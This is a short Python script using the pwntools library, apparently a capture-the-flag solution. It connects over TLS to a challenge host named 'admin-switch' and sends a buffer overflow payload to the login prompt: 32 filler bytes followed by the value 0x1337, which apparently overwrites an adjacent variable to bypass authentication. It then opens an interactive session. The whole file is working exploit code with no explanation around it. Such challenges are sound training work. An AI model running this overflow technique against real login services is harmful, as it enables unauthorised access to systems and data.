from pwn import *

pr = remote("skillsusa.cybr.club", 443, ssl=True, sni="admin-switch")

payload = b'A'*32
payload += p32(0x1337)

pr.recvuntil('Login: ')
pr.sendline(payload)

pr.interactive()

